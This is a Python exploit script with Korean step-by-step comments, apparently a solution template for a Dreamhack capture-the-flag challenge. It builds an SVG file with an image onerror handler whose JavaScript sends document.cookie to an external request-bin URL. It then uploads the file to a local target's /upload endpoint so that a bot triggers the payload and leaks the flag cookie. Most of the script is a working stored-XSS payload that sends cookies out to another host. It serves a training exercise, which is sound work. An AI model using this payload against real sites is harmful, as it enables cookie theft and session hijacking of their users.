import requests

TARGET = "http://localhost:8080"
BIN = "https://gvejzml.request.dreamhack.games"

# ─────────────────────────────────────────
# [1] 봇 크롬에서 실행될 자바스크립트 (js)
# ─────────────────────────────────────────
# 할 일: 봇 페이지의 쿠키를 꺼내서 BIN 주소로 보내기
#  - 쿠키 꺼내기: document.cookie
#  - 보내는 방법 예: 페이지 주소를 BIN으로 이동시키기 (location...)
#  - 쿠키를 주소 뒤에 붙일 때는 "?c=" 같은 이름을 붙이면 Request Bin에서 보기 편해요
#  - 파이썬 f-string으로 BIN을 끼워 넣을 수 있어요
#  ⚠️ 이 코드는 나중에 SVG "속성 값" 안에 들어가요.
#     그래서 큰따옴표(")와 작은따옴표(')가 서로 부딪히지 않게 조심하세요.
js = f"fetch('{BIN}/?c=' + encodeURIComponent(document.cookie))"

# ─────────────────────────────────────────
# [2] 업로드할 SVG 내용 만들기 (svg)
# ─────────────────────────────────────────
# 체크리스트 (main.py 필터 통과 조건)
#  - 맨 바깥은 svg 태그 + xmlns="http://www.w3.org/2000/svg"
#  - 안쪽 태그는 허용 목록에 있는 것만 쓰기 (힌트: image)
#  - "불러오기 실패" 때 실행되는 이벤트 속성에 위의 js 넣기
#  - XML 규칙: 모든 태그는 꼭 닫기 (스스로 닫는 태그는 끝에 /)
svg = f'<svg xmlns="http://www.w3.org/2000/svg"><image href="x" onerror="{js}"/></svg>'

# ─────────────────────────────────────────
# [3] 서버에 업로드 → 업로드하는 순간 봇이 출동 (app.py [②] → [③])
# ─────────────────────────────────────────
#  - 주소: TARGET + "/upload"
#  - 방식: POST, files={"file": ("파일이름.svg", svg, "image/svg+xml")}
#  - 파일 이름은 꼭 .svg로 끝나게
res = requests.post(TARGET + '/upload', files={"file": ("exploit.svg", svg, "image/svg+xml")})

# ─────────────────────────────────────────
# [4] 결과 확인
# ─────────────────────────────────────────
#  - res.status_code와 res.url을 출력해 보기 (리다이렉트된 주소에 업로드 파일명이 보여요)
#  - 그다음 브라우저에서 Request Bin 페이지를 열어 flag 쿠키가 왔는지 확인
print(res.status_code)
print(res.url)